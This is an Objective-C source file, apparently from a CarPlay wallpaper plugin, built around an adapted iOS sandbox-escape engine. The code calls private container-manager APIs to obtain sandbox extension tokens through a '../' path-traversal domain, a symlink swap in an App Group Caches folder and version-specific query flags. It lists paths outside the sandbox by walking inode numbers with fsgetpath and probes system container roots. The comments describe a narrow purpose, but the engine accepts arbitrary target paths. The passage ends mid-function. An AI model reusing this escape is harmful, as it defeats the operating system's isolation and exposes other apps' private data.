//
// CarPlayKamuiCore.m
//
// Minimal Objective-C/C bridge for accessing the CarPlay system wallpaper cache.
// The escape engine is adapted from KAMUI (MIT License):
//   https://github.com/murk-sus/kamui-escape
// KAMUI license text is distributed in plugins/carplay-wallpaper/LICENSE-KAMUI.txt.
//
// The code is intentionally limited to locating the CarPlayApp data container
// and obtaining access to the fixed wallpaper-images directory. It does not
// expose a general filesystem browser.
//

#import <Foundation/Foundation.h>
#import <UIKit/UIKit.h>
#import <CoreFoundation/CoreFoundation.h>
#import <dlfcn.h>
#import <objc/message.h>
#import <objc/runtime.h>
#import <dispatch/dispatch.h>
#import <sys/stat.h>
#import <sys/mount.h>
#import <sys/fsgetpath.h>
#import <dirent.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdio.h>

static NSString *const kCPKMGGroup = @"systemgroup.com.apple.mobilegestaltcache";
static NSString *const kCPKMGCaches = @"/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches";
static NSString *const kCPKCarPlayCacheRelative = @"Library/Caches/MappedImageCache/com.apple.CarPlayApp.wallpaper-images";
static NSString *const kCPKContainerDefaultsKey = @"CarPlayKamuiContainerPathV1";

static NSString *gCPKGroupID;
static NSString *gCPKGroupRoot;

// Lightweight counters used only to make a failed container scan explainable
// on-device. They do not expose any file content to JavaScript.
static NSString *gCPKCarPlayContainerPath;
static NSString *gCPKScanSummary;
static NSInteger gCPKFastEscapes;
static NSInteger gCPKFastItems;
static NSInteger gCPKInodeRoots;
static NSInteger gCPKInodeCandidates;
static NSInteger gCPKEscapedCandidates;
static NSInteger gCPKCarPlayCandidates;
static NSInteger gCPKRejectedTokens;
static NSInteger gCPKSwapFailures;
static NSInteger gCPKQueryNilCount;
static NSInteger gCPKTokenNilCount;
static NSInteger gCPKConsumeFailureCount;
static NSInteger gCPKPathLookups;
static NSInteger gCPKPathLookupHits;
static int64_t gCPKLastEscapeError;

#pragma mark - App group resolution

static NSString *CPKGroupID(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        // Read the app's own entitlements so the escape works with whatever
        // App Group the current signature has, rather than a hardcoded ID.
        void *security = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW);
        typedef CFTypeRef (*CPKTaskCreate)(CFAllocatorRef);
        typedef CFTypeRef (*CPKCopyEntitlement)(CFTypeRef, CFStringRef, CFErrorRef *);
        CPKTaskCreate create = (CPKTaskCreate)dlsym(RTLD_DEFAULT, "SecTaskCreateFromSelf");
        if (!create && security) create = (CPKTaskCreate)dlsym(security, "SecTaskCreateFromSelf");
        CPKCopyEntitlement copy = (CPKCopyEntitlement)dlsym(RTLD_DEFAULT, "SecTaskCopyValueForEntitlement");
        if (!copy && security) copy = (CPKCopyEntitlement)dlsym(security, "SecTaskCopyValueForEntitlement");

        if (create && copy) {
            CFTypeRef task = create(kCFAllocatorDefault);
            if (task) {
                CFTypeRef value = copy(task, CFSTR("com.apple.security.application-groups"), NULL);
                if (value && CFGetTypeID(value) == CFArrayGetTypeID()) {
                    CFArrayRef groups = (CFArrayRef)value;
                    for (CFIndex i = 0; i < CFArrayGetCount(groups); i++) {
                        CFTypeRef item = CFArrayGetValueAtIndex(groups, i);
                        if (!item || CFGetTypeID(item) != CFStringGetTypeID()) continue;
                        NSString *candidate = (__bridge NSString *)item;
                        NSURL *container = [[NSFileManager defaultManager]
                            containerURLForSecurityApplicationGroupIdentifier:candidate];
                        if (container.path.length) {
                            gCPKGroupID = [candidate copy];
                            gCPKGroupRoot = [container.path copy];
                            break;
                        }
                    }
                }
                if (value) CFRelease(value);
                CFRelease(task);
            }
        }

        if (!gCPKGroupID) {
            NSString *plistGroup = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"BuickWidgetAppGroup"];
            if (plistGroup.length) {
                NSURL *container = [[NSFileManager defaultManager]
                    containerURLForSecurityApplicationGroupIdentifier:plistGroup];
                if (container.path.length) {
                    gCPKGroupID = [plistGroup copy];
                    gCPKGroupRoot = [container.path copy];
                }
            }
        }

        if (!gCPKGroupID) {
            NSString *fallback = @"group.com.buick.lacrosse3d.widget";
            NSURL *container = [[NSFileManager defaultManager]
                containerURLForSecurityApplicationGroupIdentifier:fallback];
            if (container.path.length) {
                gCPKGroupID = [fallback copy];
                gCPKGroupRoot = [container.path copy];
            }
        }
    });
    return gCPKGroupID;
}

static NSString *CPKGroupRoot(void) {
    if (!gCPKGroupRoot) CPKGroupID();
    return gCPKGroupRoot;
}

#pragma mark - Managed container APIs

typedef void *CPKXPCObject;
typedef CPKXPCObject (*CPKXPCStringCreate)(const char *);
typedef void (*CPKXPCRelease)(CPKXPCObject);
typedef void *(*CPKQueryCreate)(void);
typedef void (*CPKQuerySetU64)(void *, uint64_t);
typedef void (*CPKQuerySetObject)(void *, CPKXPCObject);
typedef void (*CPKQuerySetCString)(void *, const char *);
typedef void *(*CPKQueryGetOne)(void *);
typedef char *(*CPKCopyToken)(void *);
typedef const char *(*CPKGetPath)(void *);
typedef void (*CPKFree)(void *);
typedef int64_t (*CPKConsume)(const char *);
typedef int64_t (*CPKReleaseToken)(int64_t);
typedef void *(*CPKLastError)(void *);
typedef const char *(*CPKErrorMessage)(void *);
typedef int (*CPKErrorPosix)(void *);

typedef struct {
    void *handle;
    CPKQueryCreate create;
    CPKQuerySetU64 setClass;
    CPKQuerySetObject setIdentifiers;
    CPKQuerySetObject setGroupIdentifiers;
    CPKQuerySetU64 setFlags;
    CPKQuerySetU64 setPart;
    CPKQuerySetCString setDomain;
    CPKQueryGetOne getOne;
    CPKCopyToken copyToken;
    CPKGetPath getPath;
    CPKFree queryFree;
    CPKConsume consume;
    CPKReleaseToken releaseToken;
    CPKLastError lastError;
    CPKErrorMessage errorMessage;
    CPKErrorPosix errorPosix;
} CPKMCM;

static CPKMCM gCPKMCM;
static CPKXPCStringCreate pCPKXPCStringCreate;
static CPKXPCRelease pCPKXPCRelease;
static int gCPKTraversalState = 0;

static void *CPKSymbol(void *handle, const char *name, const char *alternate) {
    void *symbol = dlsym(handle, name);
    if (!symbol && alternate) symbol = dlsym(handle, alternate);
    return symbol;
}

static BOOL CPKLoadMCM(void) {
    if (gCPKMCM.create) return YES;
    memset(&gCPKMCM, 0, sizeof(gCPKMCM));
    gCPKMCM.handle = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!gCPKMCM.handle) return NO;

    gCPKMCM.create = (CPKQueryCreate)CPKSymbol(gCPKMCM.handle, "container_query_create", NULL);
    gCPKMCM.setClass = (CPKQuerySetU64)CPKSymbol(gCPKMCM.handle, "container_query_set_class", NULL);
    gCPKMCM.setIdentifiers = (CPKQuerySetObject)CPKSymbol(gCPKMCM.handle, "container_query_set_identifiers", NULL);
    gCPKMCM.setGroupIdentifiers = (CPKQuerySetObject)CPKSymbol(gCPKMCM.handle, "container_query_set_group_identifiers", NULL);
    gCPKMCM.setFlags = (CPKQuerySetU64)CPKSymbol(gCPKMCM.handle, "container_query_operation_set_flags", "container_query_set_flags");
    gCPKMCM.setPart = (CPKQuerySetU64)CPKSymbol(gCPKMCM.handle, "container_query_operation_set_part", "container_query_set_part");
    gCPKMCM.setDomain = (CPKQuerySetCString)CPKSymbol(gCPKMCM.handle, "container_query_operation_set_part_domain", "container_query_set_part_domain");
    gCPKMCM.getOne = (CPKQueryGetOne)CPKSymbol(gCPKMCM.handle, "container_query_get_single_result", NULL);
    gCPKMCM.copyToken = (CPKCopyToken)CPKSymbol(gCPKMCM.handle, "container_copy_sandbox_token", NULL);
    gCPKMCM.getPath = (CPKGetPath)CPKSymbol(gCPKMCM.handle, "container_object_get_path", NULL);
    gCPKMCM.queryFree = (CPKFree)CPKSymbol(gCPKMCM.handle, "container_query_free", NULL);
    gCPKMCM.consume = (CPKConsume)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    gCPKMCM.releaseToken = (CPKReleaseToken)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    gCPKMCM.lastError = (CPKLastError)CPKSymbol(gCPKMCM.handle, "container_query_get_last_error", NULL);
    gCPKMCM.errorMessage = (CPKErrorMessage)CPKSymbol(gCPKMCM.handle, "container_error_get_message", NULL);
    gCPKMCM.errorPosix = (CPKErrorPosix)CPKSymbol(gCPKMCM.handle, "container_error_get_posix_errno", NULL);
    pCPKXPCStringCreate = (CPKXPCStringCreate)dlsym(RTLD_DEFAULT, "xpc_string_create");
    pCPKXPCRelease = (CPKXPCRelease)dlsym(RTLD_DEFAULT, "xpc_release");
    return YES;
}

static BOOL CPKMCMReady(void) {
    return gCPKMCM.create && gCPKMCM.setClass && gCPKMCM.setPart &&
           gCPKMCM.getOne && gCPKMCM.queryFree && gCPKMCM.copyToken &&
           gCPKMCM.consume && gCPKMCM.releaseToken && pCPKXPCStringCreate &&
           (gCPKMCM.setIdentifiers || gCPKMCM.setGroupIdentifiers);
}

static void CPKLogQueryError(void *query) {
    if (!query || !gCPKMCM.lastError) return;
    void *error = gCPKMCM.lastError(query);
    if (!error) return;
    int posix = gCPKMCM.errorPosix ? gCPKMCM.errorPosix(error) : 0;
    const char *message = gCPKMCM.errorMessage ? gCPKMCM.errorMessage(error) : NULL;
    NSLog(@"[CarPlayKamui] query error posix=%d %s", posix, message ? message : "(none)");
}

#pragma mark - File system helpers

static void CPKRecover(NSString *path, NSString *backup) {
    NSFileManager *fm = [NSFileManager defaultManager];
    if (![fm fileExistsAtPath:backup]) return;
    [fm removeItemAtPath:path error:nil];
    if (![fm moveItemAtPath:backup toPath:path error:nil]) {
        NSLog(@"[CarPlayKamui] recover %@ -> %@ failed", backup, path);
    }
}

static BOOL CPKSwapPath(NSString *path, NSString *target, NSString *backup) {
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:backup error:nil];
    if ([fm fileExistsAtPath:path]) {
        if (![fm moveItemAtPath:path toPath:backup error:nil]) return NO;
    }
    unlink(path.fileSystemRepresentation);
    errno = 0;
    if (symlink(target.fileSystemRepresentation, path.fileSystemRepresentation) != 0) {
        NSLog(@"[CarPlayKamui] symlink %@ -> %@ failed errno=%d", path, target, errno);
        if ([fm fileExistsAtPath:backup]) [fm moveItemAtPath:backup toPath:path error:nil];
        return NO;
    }
    return YES;
}

static void CPKRestorePath(NSString *path, NSString *backup) {
    NSFileManager *fm = [NSFileManager defaultManager];
    if ([fm fileExistsAtPath:backup]) {
        [fm removeItemAtPath:path error:nil];
        if (![fm moveItemAtPath:backup toPath:path error:nil]) {
            NSLog(@"[CarPlayKamui] restore %@ -> %@ failed", backup, path);
        }
        return;
    }
    if ([fm fileExistsAtPath:path]) {
        struct stat st;
        if (lstat(path.fileSystemRepresentation, &st) == 0 && S_ISLNK(st.st_mode)) {
            [fm removeItemAtPath:path error:nil];
        }
    }
    if (![fm fileExistsAtPath:path]) {
        [fm createDirectoryAtPath:path withIntermediateDirectories:YES attributes:nil error:nil];
    }
}

// Enumerate top-level entries under a directory using fsgetpath. This is the
// same approach KAMUI's BQTool uses to avoid direct directory reads outside the
// app sandbox.
static char *CPKListTopLevel(const char *path, int64_t maxInode) {
    struct statfs fs;
    if (statfs(path, &fs) != 0) return NULL;
    fsid_t fsid = fs.f_fsid;
    size_t capacity = 65536;
    size_t length = 0;
    size_t pathLength = strlen(path);
    char *output = malloc(capacity);
    if (!output) return NULL;
    output[0] = '\0';
    char buffer[1200];

    for (uint64_t inode = 1; inode <= (uint64_t)maxInode; inode++) {
        ssize_t n = fsgetpath(buffer, sizeof(buffer), &fsid, inode);
        if (n <= 0) continue;
        const char *candidate = buffer;
        if (strncmp(candidate, "/private/var/", 13) == 0) candidate += 8;
        if (strncmp(candidate, path, pathLength) != 0 || candidate[pathLength] != '/') continue;
        if (strchr(candidate + pathLength + 1, '/')) continue;
        size_t needed = strlen(candidate) + 2;
        if (length + needed > capacity) {
            capacity *= 2;
            char *grown = realloc(output, capacity);
            if (!grown) break;
            output = grown;
        }
        length += snprintf(output + length, capacity - length, "%s\n", candidate);
    }
    return output;
}

#pragma mark - Escape engine

static NSString *CPKDots(int count) {
    NSMutableArray<NSString *> *parts = [NSMutableArray array];
    for (int i = 0; i < count; i++) [parts addObject:@".."];
    return [parts componentsJoinedByString:@"/"];
}

static int64_t CPKQueryEscape(uint64_t containerClass, NSString *identifier, BOOL group,
                              uint64_t part, NSString *domain, uint64_t flags,
                              NSString **pathOut) {
    if (!CPKMCMReady() || !identifier.length) return -2;
    void *query = gCPKMCM.create();
    if (!query) return -2;
    gCPKMCM.setClass(query, containerClass);
    CPKXPCObject xpcString = pCPKXPCStringCreate ? pCPKXPCStringCreate(identifier.UTF8String) : NULL;
    if (group && gCPKMCM.setGroupIdentifiers) gCPKMCM.setGroupIdentifiers(query, xpcString);
    else if (gCPKMCM.setIdentifiers) gCPKMCM.setIdentifiers(query, xpcString);
    else if (gCPKMCM.setGroupIdentifiers) gCPKMCM.setGroupIdentifiers(query, xpcString);
    if (gCPKMCM.setPart) gCPKMCM.setPart(query, part);
    if (domain.length && gCPKMCM.setDomain) gCPKMCM.setDomain(query, domain.UTF8String);
    if (gCPKMCM.setFlags) gCPKMCM.setFlags(query, flags);
    if (xpcString && pCPKXPCRelease) pCPKXPCRelease(xpcString);

    void *result = gCPKMCM.getOne(query);
    NSString *resolvedPath = nil;
    if (result && gCPKMCM.getPath) {
        const char *path = gCPKMCM.getPath(result);
        if (path) resolvedPath = [NSString stringWithUTF8String:path];
    }
    char *token = (result && gCPKMCM.copyToken) ? gCPKMCM.copyToken(result) : NULL;
    if (!result) {
        gCPKQueryNilCount += 1;
        CPKLogQueryError(query);
    } else if (!token) {
        gCPKTokenNilCount += 1;
    }
    int64_t handle = -5;
    if (token && gCPKMCM.consume) {
        handle = gCPKMCM.consume(token);
        if (handle < 0) gCPKConsumeFailureCount += 1;
    }
    if (token) free(token);
    gCPKMCM.queryFree(query);
    if (handle >= 0 && pathOut) *pathOut = resolvedPath;
    return handle;
}

// Class-2 container lookup by bundle identifier. This returns a container
// path without requiring a sandbox token, so the plugin can use the live
// container path even on builds where class-7 token issuance is restricted.
// The query shape matches CarPlayWallpaperStudio's live-container lookup:
// set_identifiers, flags 0x900000000, part 0, get_path.
static NSString *CPKQueryContainerPath(uint64_t containerClass, NSString *identifier,
                                       uint64_t part, uint64_t flags) {
    if (!CPKMCMReady() || !identifier.length) return nil;
    void *query = gCPKMCM.create();
    if (!query) return nil;

    gCPKMCM.setClass(query, containerClass);
    CPKXPCObject xpcString = pCPKXPCStringCreate ? pCPKXPCStringCreate(identifier.UTF8String) : NULL;
    if (gCPKMCM.setIdentifiers) gCPKMCM.setIdentifiers(query, xpcString);
    else if (gCPKMCM.setGroupIdentifiers) gCPKMCM.setGroupIdentifiers(query, xpcString);
    if (gCPKMCM.setFlags) gCPKMCM.setFlags(query, flags);
    if (gCPKMCM.setPart) gCPKMCM.setPart(query, part);
    if (xpcString && pCPKXPCRelease) pCPKXPCRelease(xpcString);

    void *result = gCPKMCM.getOne(query);
    NSString *resolvedPath = nil;
    if (result && gCPKMCM.getPath) {
        const char *path = gCPKMCM.getPath(result);
        if (path) resolvedPath = [NSString stringWithUTF8String:path];
    }
    if (!result) {
        gCPKQueryNilCount += 1;
        CPKLogQueryError(query);
    }
    gCPKMCM.queryFree(query);
    return resolvedPath;
}

static BOOL CPKStatDirectory(NSString *path) {
    if (!path.length) return NO;
    struct stat st;
    return stat(path.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode);
}

static id CPKObjCMsgSendId(id target, NSString *selectorName) {
    SEL selector = NSSelectorFromString(selectorName);
    if (!target || !selector || ![target respondsToSelector:selector]) return nil;
    return ((id (*)(id, SEL))objc_msgSend)(target, selector);
}

static NSString *CPKLaunchServicesProxyContainer(id proxy, NSString *bundleID) {
    if (!proxy || !bundleID.length) return nil;
    NSString *identifier = CPKObjCMsgSendId(proxy, @"bundleIdentifier");
    if (![identifier isEqualToString:bundleID]) return nil;
    id url = CPKObjCMsgSendId(proxy, @"dataContainerURL");
    if (![url isKindOfClass:[NSURL class]]) return nil;
    NSString *path = ((NSURL *)url).path;
    return path.length ? path : nil;
}

// LaunchServices is an additional read-only path source for system apps when
// ContainerManager class-2 lookup is unavailable. It is only used to obtain a
// candidate path; class-7 token ownership is still validated separately.
static NSString *CPKLaunchServicesContainerPath(NSString *bundleID) {
    if (!bundleID.length) return nil;
    @try {
        Class workspaceClass = NSClassFromString(@"LSApplicationWorkspace");
        if (!workspaceClass) return nil;
        SEL defaultSelector = NSSelectorFromString(@"defaultWorkspace");
        if (![(id)workspaceClass respondsToSelector:defaultSelector]) return nil;
        id workspace = ((id (*)(Class, SEL))objc_msgSend)(workspaceClass, defaultSelector);
        if (!workspace) return nil;

        NSArray *apps = CPKObjCMsgSendId(workspace, @"allInstalledApplications");
        if (![apps isKindOfClass:[NSArray class]]) {
            apps = CPKObjCMsgSendId(workspace, @"allApplications");
        }
        if (![apps isKindOfClass:[NSArray class]]) return nil;

        for (id app in apps) {
            NSString *path = CPKLaunchServicesProxyContainer(app, bundleID);
            if (path.length) return path;
            NSArray *plugins = CPKObjCMsgSendId(app, @"plugInKitPlugins");
            if (![plugins isKindOfClass:[NSArray class]]) continue;
            for (id plugin in plugins) {
                path = CPKLaunchServicesProxyContainer(plugin, bundleID);
                if (path.length) return path;
            }
        }
    } @catch (__unused NSException *exception) {
        return nil;
    }
    return nil;
}

static BOOL CPKCanOpenPath(NSString *path) {
    if (!path.length) return NO;
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    if (fd >= 0) {
        close(fd);
        return YES;
    }
    return NO;
}

static NSString *CPKCanonicalTargetPath(NSString *path) {
    if (!path.length) return path;
    if ([path hasPrefix:@"/private/var/"]) return path;
    if ([path hasPrefix:@"/var/"]) return [@"/private" stringByAppendingString:path];
    return path;
}

static int64_t CPKEscapeBySymlink(NSString *target, NSString **linkOut) {
    NSString *groupRoot = CPKGroupRoot();
    NSString *groupId = CPKGroupID();
    if (!groupRoot.length || !groupId.length) return -1;

    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *library = [groupRoot stringByAppendingPathComponent:@"Library"];
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    NSString *backup = [library stringByAppendingPathComponent:@"Caches.bqtool"];
    NSString *canonicalTarget = CPKCanonicalTargetPath(target);
    [fm createDirectoryAtPath:library withIntermediateDirectories:YES attributes:nil error:nil];
    CPKRecover(library, [groupRoot stringByAppendingPathComponent:@"Library.bq_orig"]);
    CPKRecover(caches, backup);
    if (![fm fileExistsAtPath:caches]) {
        [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
    }
    if (!CPKSwapPath(caches, canonicalTarget, backup)) {
        gCPKSwapFailures += 1;
        CPKRestorePath(caches, backup);
        return -2;
    }

    // Match the working CarPlayWallpaperStudio 1.9.84 query sequence. On
    // iOS 27 the known flag sets are 0x8000000000 and 0x8100000000; iOS 26
    // additionally uses 0x800000000. Current worse_query/App Group code also
    // tries 0x800000000, so keep it as a final 27.3 fallback. The target is
    // the private /private/var path; a consumed token is only accepted after
    // opening the resolved target directory.
    NSOperatingSystemVersion os = NSProcessInfo.processInfo.operatingSystemVersion;
    uint64_t flagCandidates[3];
    size_t flagCount = 0;
    if (os.majorVersion == 26) {
        flagCandidates[flagCount++] = 0x8000000000ULL;
        flagCandidates[flagCount++] = 0x800000000ULL;
        flagCandidates[flagCount++] = 0x8100000000ULL;
    } else if (os.majorVersion >= 27) {
        flagCandidates[flagCount++] = 0x8000000000ULL;
        flagCandidates[flagCount++] = 0x8100000000ULL;
        // iOS 27.3 can reject the two historical flag sets on app-group
        // targets while still accepting the bit-35 operation used by the
        // current worse_query / App Group code paths.
        flagCandidates[flagCount++] = 0x800000000ULL;
    } else {
        flagCandidates[flagCount++] = 0x8100000000ULL;
    }
    int64_t lastError = -5;
    for (size_t mode = 0; mode < 2; mode++) {
        BOOL useGroupIdentifier = (mode == 0);
        for (size_t i = 0; i < flagCount; i++) {
            NSString *resolvedPath = nil;
            int64_t handle = CPKQueryEscape(
                7, groupId, useGroupIdentifier, 3, @"", flagCandidates[i], &resolvedPath
            );
            if (handle < 0) {
                lastError = handle;
                continue;
            }
            BOOL authorized = CPKCanOpenPath(canonicalTarget) || CPKCanOpenPath(target) || CPKCanOpenPath(caches);
            if (authorized) {
                if (linkOut) *linkOut = caches;
                return handle;
            }
            // The sandbox extension was issued but did not authorize this
            // directory. Release it so the next candidate can be tried.
            if (gCPKMCM.releaseToken) gCPKMCM.releaseToken(handle);
            gCPKRejectedTokens += 1;
            lastError = -5;
        }
    }
    CPKRestorePath(caches, backup);
    return lastError;
}

static int64_t CPKEscape(NSString *target, NSString **linkOut) {
    if (!target.length) return -1;
    if (!CPKLoadMCM()) return -2;
    int64_t lastError = -1;

    // Class-13 part-domain traversal. Works on some builds where that path is
    // not patched and does not need an App Group.
    if (gCPKTraversalState >= 0 && target.isAbsolutePath) {
        NSString *domain = [CPKDots(12) stringByAppendingString:target];
        NSString *path = nil;
        int64_t handle = CPKQueryEscape(13, kCPKMGGroup, YES, 3, domain, 0x8100000000ULL, &path);
        if (handle >= 0) {
            gCPKTraversalState = 1;
            if (linkOut) *linkOut = path ?: target;
            return handle;
        }
        gCPKTraversalState = -1;
        lastError = handle;
    }

    // Class-7 App Group part-directory symlink, used by KAMUI on current iOS.
    NSString *groupId = CPKGroupID();
    if (groupId.length) {
        NSString *link = nil;
        int64_t handle = CPKEscapeBySymlink(target, &link);
        if (handle >= 0) {
            if (linkOut) *linkOut = link;
            return handle;
        }
        lastError = handle;
    }

    // Direct MobileGestalt query used by some older builds.
    if ([target isEqualToString:kCPKMGCaches]) {
        NSString *path = nil;
        int64_t handle = CPKQueryEscape(13, kCPKMGGroup, YES, 3, @"", 0x8100000000ULL, &path);
        if (handle >= 0) {
            if (linkOut) *linkOut = path ?: target;
            return handle;
        }
        lastError = handle;
    }

    // Older class-12 geod traversal fallback.
    if (target.isAbsolutePath) {
        NSString *domain = [CPKDots(12) stringByAppendingString:target];
        NSString *path = nil;
        int64_t handle = CPKQueryEscape(12, @"com.apple.geod", NO, 3, domain, 0x8100000000ULL, &path);
        if (handle >= 0) {
            if (linkOut) *linkOut = path ?: target;
            return handle;
        }
        lastError = handle;
    }
    return lastError;
}

static void CPKEndEscape(int64_t handle) {
    if (handle >= 0 && gCPKMCM.releaseToken) gCPKMCM.releaseToken(handle);
    NSString *groupRoot = CPKGroupRoot();
    if (!groupRoot.length) return;
    NSString *library = [groupRoot stringByAppendingPathComponent:@"Library"];
    NSString *caches = [library stringByAppendingPathComponent:@"Caches"];
    NSString *backup = [library stringByAppendingPathComponent:@"Caches.bqtool"];
    CPKRestorePath(caches, backup);
}

// On newer builds the MCM token may only be issued when the app-group Caches
// symlink points at a container part (or at the exact wallpaper directory),
// not at a container root. Try the same scopes used by CarPlayWallpaperStudio:
// exact wallpaper directory -> container Library/Caches -> container root.
// The caller owns the returned sandbox handle and must call CPKEndEscape.
static BOOL CPKContainerCacheThroughEscape(NSString *container, NSString **linkOut, int64_t *handleOut) {
    if (!container.length) return NO;
    NSString *exactTarget = [container stringByAppendingPathComponent:kCPKCarPlayCacheRelative];
    NSString *cachesTarget = [container stringByAppendingPathComponent:@"Library/Caches"];
    NSArray<NSArray<NSString *> *> *variants = @[
        @[exactTarget, @""],
        @[cachesTarget, @"MappedImageCache/com.apple.CarPlayApp.wallpaper-images"],
        @[container, kCPKCarPlayCacheRelative],
    ];

    for (NSArray<NSString *> *variant in variants) {
        NSString *link = nil;
        int64_t handle = CPKEscape(variant[0], &link);
        if (handle < 0) continue;
        NSString *cacheDir = variant[1].length
            ? [link stringByAppendingPathComponent:variant[1]]
            : link;
        if (CPKStatDirectory(cacheDir)) {
            if (linkOut) *linkOut = cacheDir;
            if (handleOut) *handleOut = handle;
            else CPKEndEscape(handle);
            return YES;
        }
        CPKEndEscape(handle);
    }
    return NO;
}

static BOOL CPKPrepare(void) {
    if (!CPKLoadMCM() || !CPKMCMReady()) return NO;
    return CPKGroupID().length > 0 && CPKGroupRoot().length > 0;
}

static void CPKUpdateScanSummary(void) {
    gCPKScanSummary = [NSString stringWithFormat:
        @"fastOK=%ld fastItems=%ld inodeRoots=%ld candidates=%ld tokens=%ld rejected=%ld swapFail=%ld qNil=%ld tNil=%ld cFail=%ld carPlayApps=%ld lookups=%ld lookupHits=%ld lastErr=%lld",
        (long)gCPKFastEscapes, (long)gCPKFastItems, (long)gCPKInodeRoots,
        (long)gCPKInodeCandidates, (long)gCPKEscapedCandidates,
        (long)gCPKRejectedTokens, (long)gCPKSwapFailures,
        (long)gCPKQueryNilCount, (long)gCPKTokenNilCount,
        (long)gCPKConsumeFailureCount, (long)gCPKCarPlayCandidates,
        (long)gCPKPathLookups, (long)gCPKPathLookupHits,
        (long long)gCPKLastEscapeError];
}

#pragma mark - CarPlay container discovery

static NSString *CPKFindCarPlayContainer(void) {
    gCPKCarPlayContainerPath = nil;
    gCPKScanSummary = nil;
    gCPKFastEscapes = 0;
    gCPKFastItems = 0;
    gCPKInodeRoots = 0;
    gCPKInodeCandidates = 0;
    gCPKEscapedCandidates = 0;
    gCPKCarPlayCandidates = 0;
    gCPKRejectedTokens = 0;
    gCPKSwapFailures = 0;
    gCPKQueryNilCount = 0;
    gCPKTokenNilCount = 0;
    gCPKConsumeFailureCount = 0;
    gCPKPathLookups = 0;
    gCPKPathLookupHits = 0;
    gCPKLastEscapeError = 0;

    // Fast path: the container path found on a previous run.
    NSString *cached = [[NSUserDefaults standardUserDefaults] stringForKey:kCPKContainerDefaultsKey];
    if (cached.length) {
        NSString *link = nil;
        int64_t handle = 0;
        if (CPKContainerCacheThroughEscape(CPKCanonicalTargetPath(cached), &link, &handle)) {
            CPKEndEscape(handle);
            return cached;
        }
        [[NSUserDefaults standardUserDefaults] removeObjectForKey:kCPKContainerDefaultsKey];
    }

    // Current ContainerManager builds allow a class-2 path lookup for system
    // apps even when a class-7 sandbox token is refused. Studio resolves the
    // helper/container this way before asking class 7 for the cache part.
    NSString *lookupFallback = nil;
    for (NSString *identifier in @[@"com.apple.CarPlayWallpaper", @"com.apple.CarPlayApp"]) {
        gCPKPathLookups += 1;
        NSString *lookupPath = CPKQueryContainerPath(2, identifier, 0, 0x900000000ULL);
        if (!lookupPath.length) continue;
        NSString *container = CPKCanonicalTargetPath(lookupPath);
        gCPKPathLookupHits += 1;
        gCPKCarPlayCandidates += 1;
        if (!lookupFallback) lookupFallback = container;
        gCPKCarPlayContainerPath = [container copy];
        NSString *link = nil;
        int64_t handle = 0;
        if (CPKContainerCacheThroughEscape(container, &link, &handle)) {
            CPKEndEscape(handle);
            [[NSUserDefaults standardUserDefaults] setObject:container forKey:kCPKContainerDefaultsKey];
            [[NSUserDefaults standardUserDefaults] synchronize];
            return container;
        }
    }
    // LaunchServices can still return the CarPlayWallpaper data container
    // when the class-2 MCM path query is unavailable to a sideloaded app.
    gCPKPathLookups += 1;
    NSString *lsPath = CPKLaunchServicesContainerPath(@"com.apple.CarPlayWallpaper");
    if (lsPath.length) {
        NSString *container = CPKCanonicalTargetPath(lsPath);
        gCPKPathLookupHits += 1;
        gCPKCarPlayCandidates += 1;
        if (!lookupFallback) lookupFallback = container;
        gCPKCarPlayContainerPath = [container copy];
        NSString *link = nil;
        int64_t handle = 0;
        if (CPKContainerCacheThroughEscape(container, &link, &handle)) {
            CPKEndEscape(handle);
            [[NSUserDefaults standardUserDefaults] setObject:container forKey:kCPKContainerDefaultsKey];
            [[NSUserDefaults standardUserDefaults] synchronize];
            return container;
        }
    }
    // The class-2 identifier is the same one used by the working Studio. If
    // its container was found but the class-7 lease was refused, continuing
    // with a 1100-container fsgetpath scan would only hide the real error.
    if (lookupFallback.length) {
        gCPKCarPlayContainerPath = [lookupFallback copy];
        CPKUpdateScanSummary();
        return lookupFallback;
    }

    NSArray<NSString *> *roots = @[
        @"/var/mobile/Containers/Data/Application",
        @"/var/mobile/Containers/Shared/AppGroup",
        @"/var/containers/Shared/SystemGroup",
        @"/var/containers/Data/System",
        @"/var/mobile/Containers/Data/InternalDaemon",
        @"/var/mobile/Containers/Data/PluginKitPlugin",
    ];

    // Some container-manager builds allow a class-7 token on the application
    // root itself. Try that first: it avoids an fsgetpath scan per container.
    for (NSString *root in roots) {
        NSString *rootLink = nil;
        int64_t rootHandle = CPKEscape(root, &rootLink);
        if (rootHandle < 0) {
            gCPKLastEscapeError = rootHandle;
            continue;
        }
        gCPKFastEscapes += 1;

        NSMutableArray<NSString *> *children = [NSMutableArray array];
        NSError *listError = nil;
        NSArray<NSString *> *items = [[NSFileManager defaultManager] contentsOfDirectoryAtPath:rootLink error:&listError];
        if (items) {
            gCPKFastItems += (NSInteger)items.count;
            for (NSString *item in items) {
                NSString *candidate = [root stringByAppendingPathComponent:item];
                NSString *cacheDir = [rootLink stringByAppendingPathComponent:item];
                cacheDir = [cacheDir stringByAppendingPathComponent:kCPKCarPlayCacheRelative];
                struct stat st;
                if (stat(cacheDir.fileSystemRepresentation, &st) == 0 && S_ISDIR(st.st_mode)) {
                    [children addObject:candidate];
                    break;
                }
            }
        }
        CPKEndEscape(rootHandle);
        if (children.count) {
            NSString *found = children.firstObject;
            [[NSUserDefaults standardUserDefaults] setObject:found forKey:kCPKContainerDefaultsKey];
            [[NSUserDefaults standardUserDefaults] synchronize];
            return found;
        }
    }

    for (NSString *root in roots) {
        char *listing = CPKListTopLevel(root.fileSystemRepresentation, 400000);
        if (!listing) continue;
        NSString *listingString = [NSString stringWithUTF8String:listing];
        free(listing);
